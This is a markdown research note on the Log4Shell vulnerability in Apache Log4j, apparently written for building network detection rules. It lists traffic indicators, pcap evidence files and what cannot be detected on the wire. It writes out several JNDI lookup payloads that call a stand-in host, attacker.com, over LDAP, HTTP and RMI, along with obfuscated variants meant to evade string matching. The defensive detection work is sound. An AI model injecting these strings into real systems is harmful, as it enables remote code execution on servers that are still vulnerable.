# Research: CVE-2021-44228 (Log4Shell)

## Attack Description
CVE-2021-44228 (Log4Shell) is a critical remote code execution vulnerability in Apache Log4j 2.x (versions 2.0-beta9 through 2.15.0). The vulnerability exploits the JNDI Lookup feature: when Log4j processes a log message containing a JNDI lookup string like `${jndi:ldap://attacker.com:1389/Exploit}`, it performs a JNDI lookup that can connect to a malicious LDAP server controlled by the attacker. The LDAP server can then return a malicious Java class that gets loaded and executed on the victim.

## Network-Observable Indicators

| # | Indicator | Protocol/Port | Source |
|---|-----------|---------------|--------|
| 1 | HTTP request URI containing JNDI lookup string (`${jndi:...}`) | HTTP (80/443/8080/etc.) | CVE record, pcap evidence |
| 2 | URL-encoded variant: `${${::-j}${::-n}${::-d}${::-i}:...}` to bypass simple string matching | HTTP (80/443/8080/etc.) | CVE record, packetstormsecurity regexes |
| 3 | LDAP connection to port 1389 (or 636 for LDAPS) initiated by the vulnerable host | LDAP (1389/636) | CVE record, pcap evidence |
| 4 | HTTP request to port 8080 for a remote class file (second-stage payload download) | HTTP (8080) | CVE record, pcap evidence |

## Attack Variants (Encoding/Evasion)

1. **Plain JNDI**: `${jndi:ldap://attacker.com:1389/Exploit}`
2. **Hex-encoded**: `${jndi:ldap://%61%74%74%61...}`
3. **Case-switch evasion**: `${${::-j}${::-n}${::-d}${::-i}:...}` — each character is individually lowercased via `${::-x}`, bypassing naive `${jndi` string matching
4. **Nested JNDI**: `${${lower:jndi}:...}` or `${${lower:${lower:j}}}${lower:ndi}:...}`
5. **HTTP-based JNDI**: `${jndi:http://attacker.com/Exploit}`
6. **RMI-based JNDI**: `${jndi:rmi://attacker.com/Exploit}`

## Evidence Plan

- **Evidence pcap**: `check/pcap/77.log4shel_ldap_uri_params_ev0_1request.pcap` (already in repo)
  - Contains: HTTP request with URL-encoded JNDI payload → LDAP connection → HTTP class download
  - SHA-256: to be computed
- **Benign pcap**: `check/pcap/http_1flow_p30.pcap` (standard HTTP traffic, no JNDI)

## Not Detectable on the Wire

- Log4j library version on the host
- File system artifacts
- Process memory inspection
- Java class loading
